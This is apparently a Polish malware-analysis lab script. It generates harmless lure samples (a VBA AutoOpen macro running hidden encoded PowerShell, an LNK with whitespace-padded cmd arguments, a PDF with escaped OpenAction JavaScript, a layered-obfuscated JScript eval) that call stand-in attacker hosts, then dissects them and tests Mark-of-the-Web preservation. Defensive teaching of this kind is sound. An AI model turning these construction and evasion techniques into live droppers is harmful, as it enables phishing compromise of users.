"""Lab 32/04: cztery przynęty — makro VBA, skrót LNK, PDF i skrypt JScript — rozebrane bez otwierania.

Uruchomienie:  python ns32_04_docs_lab.py [--json] [--pakiety katalog]     (pakiety: oletools, LnkParse3)
Próbki powstają w pamięci i są nieszkodliwe: końcowe polecenie wypisuje słowo TEST, a domeny *.atak.example nie istnieją.
Część o Mark-of-the-Web wymaga Windows i NTFS; używa pliku tekstowego.
"""
import base64, contextlib, io, json, os, re, shutil, struct, subprocess, sys, tempfile, urllib.parse, zipfile, zlib
from pathlib import Path

sys.stdout.reconfigure(encoding='utf-8')
PS = 'power' + 'shell'


def adres(n):
    return 'https://etap2-%s.atak.example/a' % n


# ---------- próbki ----------
def makro():
    kod = base64.b64encode(('Write-Output TEST # ' + adres('makro')).encode('utf-16-le')).decode()
    cz = [kod[i:i + 40] for i in range(0, len(kod), 40)]
    w = ['Attribute VB_Name = "Faktura"', 'Sub AutoOpen()', '  Dim p, k', '  p = StrReverse("%s")' % PS[::-1], '  k = "%s"' % cz[0]] + ['  k = k & "%s"' % c for c in cz[1:]]
    return '\n'.join(w + ['  p = p & " -w hidden -" & Chr(101) & "nc "', '  CreateObject("WScript." & "Shell").Run p & k, 0', 'End Sub']) + '\n'


def lnk():
    arg = '/c' + ' ' * 260 + 'echo TEST & rem ' + adres('lnk')
    s = lambda t: struct.pack('<H', len(t)) + t.encode('utf-16-le')
    flagi = 0x04 | 0x08 | 0x20 | 0x40 | 0x80        # nazwa, ścieżka względna, argumenty, ikona, unicode
    nag = struct.pack('<I', 0x4C) + bytes.fromhex('0114020000000000c000000000000046') + struct.pack('<II', flagi, 0x20) + b'\0' * 24 + struct.pack('<IIIHHII', 0, 0, 7, 0, 0, 0, 0)
    return nag + s('Faktura 12/2026') + s('..\\..\\Windows\\System32\\cmd.exe') + s(arg) + s('%ProgramFiles%\\Czytnik\\pdf.ico') + b'\0' * 4


def pdf():
    js = zlib.compress(('app.launchURL("%s", true);' % adres('pdf')).encode())
    return (b'%PDF-1.7\n1 0 obj<</Type/Catalog/Pages 3 0 R/Open#41ction 2 0 R>>endobj\n2 0 obj<</S/J#61va#53cript/JS 4 0 R>>endobj\n3 0 obj<</Type/Pages/Kids[]/Count 0>>endobj\n'
            b'4 0 obj<</Length ' + str(len(js)).encode() + b'/Filter/FlateDecode>>stream\n' + js + b'\nendstream endobj\ntrailer<</Root 1 0 R>>\n%%EOF')


def skrypt():
    t = 'WScript.Echo("TEST"); // ' + adres('js')
    w1 = ''.join('%%%02x' % ord(c) for c in t)          # warstwa 1: kodowanie procentowe
    w2 = [ord(c) + 7 for c in w1]                       # warstwa 2: przesunięte kody znaków
    return 'var q=[%s];var s="";for(var i=0;i<q.length;i++)s+=String.fromCharCode(q[i]-7);eval(unescape(s));' % ','.join(map(str, w2))


# ---------- analiza ----------
def analiza_vba(kod):
    from oletools.olevba import VBA_Parser
    with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
        v = VBA_Parser('faktura.bas', data=kod.encode())
        wy = [list(map(str, x[:2])) for x in v.analyze_macros()]
        v.close()
    # ręczne odtworzenie tekstu: sklej przypisania k, potem base64 → UTF-16
    b64 = ''.join(re.findall(r'k = (?:k & )?"([^"]+)"', kod))
    pol = re.search(r'StrReverse\("([^"]+)"\)', kod).group(1)[::-1] + re.sub(r'Chr\((\d+)\)', lambda m: '"%s"' % chr(int(m[1])), re.search(r'p = p & (.+)', kod).group(1)).replace('" & "', '').strip('"')
    return {'olevba': sorted({(a, b) for a, b in wy if a in ('AutoExec', 'Suspicious', 'IOC')}), 'polecenie': pol.strip(), 'odkodowane': base64.b64decode(b64).decode('utf-16-le'), 'adres_wprost': 'https' in kod}


def analiza_lnk(d):
    import LnkParse3
    j = LnkParse3.lnk_file(io.BytesIO(d)).get_json()['data']
    a = j['command_line_arguments']
    return {'cel': j['relative_path'], 'opis': j.get('description'), 'ikona': j['icon_location'], 'dlugosc': len(a), 'poczatek_260': a[:260].strip(), 'spacje': max(map(len, re.findall(' +', a))), 'argumenty': re.sub(' {10,}', ' […] ', a)}


SLOWA = [b'/JavaScript', b'/JS', b'/OpenAction', b'/Launch', b'/EmbeddedFile', b'/URI']


def analiza_pdf(d):
    n = re.sub(rb'#([0-9A-Fa-f]{2})', lambda m: bytes.fromhex(m[1].decode()), d)
    ile = lambda b: {s.decode(): len(re.findall(re.escape(s) + rb'(?![A-Za-z])', b)) for s in SLOWA}
    st = [zlib.decompress(x).decode() for x in re.findall(rb'/FlateDecode>>stream\n(.+?)\nendstream', d, re.S)]
    return {'wprost': ile(d), 'po_normalizacji': ile(n), 'strumienie': st, 'adres_wprost': b'https' in d}


def analiza_js(t):
    q = list(map(int, re.search(r'\[([\d,]+)\]', t).group(1).split(',')))
    k = int(re.search(r'q\[i\]-(\d+)', t).group(1))
    w2 = ''.join(chr(x - k) for x in q)
    return {'dlugosc': len(t), 'po_warstwie_2': w2[:36] + '…', 'wynik': urllib.parse.unquote(w2), 'adres_wprost': 'https' in t}


def motw():
    """Które sposoby kopiowania i rozpakowania zachowują znacznik Zone.Identifier?"""
    if os.name != 'nt':
        return None
    kat = Path(tempfile.mkdtemp(prefix='ns3204_', dir=os.environ.get('LAB_TMP')))
    ma = lambda p: os.path.exists(str(p) + ':Zone.Identifier')
    try:
        z = kat / 'paczka.zip'
        with zipfile.ZipFile(z, 'w') as f:
            f.writestr('notatka.txt', 'TEST')
        with open(str(z) + ':Zone.Identifier', 'w') as f:
            f.write('[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=https://pliki.atak.example/paczka.zip\r\n')
        W = {'pobrany ZIP': ma(z)}
        shutil.copy(z, kat / 'a.zip')
        W['kopia przez Python shutil.copy'] = ma(kat / 'a.zip')
        subprocess.run(['powershell', '-NoProfile', '-Command', "Copy-Item -LiteralPath '%s' '%s'; Expand-Archive -LiteralPath '%s' -DestinationPath '%s'" % (z, kat / 'b.zip', z, kat / 'ps')], check=True, capture_output=True)
        W['kopia przez Copy-Item'] = ma(kat / 'b.zip')
        with zipfile.ZipFile(z) as f:
            f.extractall(kat / 'py')
        W['plik rozpakowany przez Python zipfile'] = ma(kat / 'py' / 'notatka.txt')
        W['plik rozpakowany przez Expand-Archive 5.1'] = ma(kat / 'ps' / 'notatka.txt')
        jar = Path(os.environ['JAVA_HOME']) / 'bin' / 'jar.exe'
        (kat / 'jar').mkdir()
        subprocess.run([str(jar), 'xf', str(z)], cwd=kat / 'jar', check=True, capture_output=True)
        W['plik rozpakowany przez jar xf'] = ma(kat / 'jar' / 'notatka.txt')
        return W
    finally:
        shutil.rmtree(kat, ignore_errors=True)


def main():
    kat = None
    if '--pakiety' in sys.argv:
        sys.path.insert(0, sys.argv[sys.argv.index('--pakiety') + 1])
    else:
        kat = tempfile.mkdtemp(prefix='ns3204p_', dir=os.environ.get('LAB_TMP'))
        subprocess.run([sys.executable, '-m', 'pip', 'install', '-q', '--target', kat, 'oletools==0.60.2', 'LnkParse3==1.7.0'], check=True, capture_output=True)
        sys.path.insert(0, kat)
    try:
        m, l, p, j = makro(), lnk(), pdf(), skrypt()
        W = {'makro': analiza_vba(m), 'makro_kod': m, 'lnk': analiza_lnk(l), 'pdf': analiza_pdf(p), 'pdf_obiekty': p.split(b'4 0 obj')[0].decode(), 'js': analiza_js(j), 'js_poczatek': j[:60] + '…' + j[-95:], 'motw': motw()}
        W['adresy'] = sorted({x for t in (W['makro']['odkodowane'], W['lnk']['argumenty'], ' '.join(W['pdf']['strumienie']), W['js']['wynik']) for x in re.findall(r'https://[\w.-]+/\w+', t)})
        print(json.dumps(W, ensure_ascii=False, indent=None if '--json' in sys.argv else 1))
    finally:
        if kat:
            shutil.rmtree(kat, ignore_errors=True)


if __name__ == '__main__':
    main()
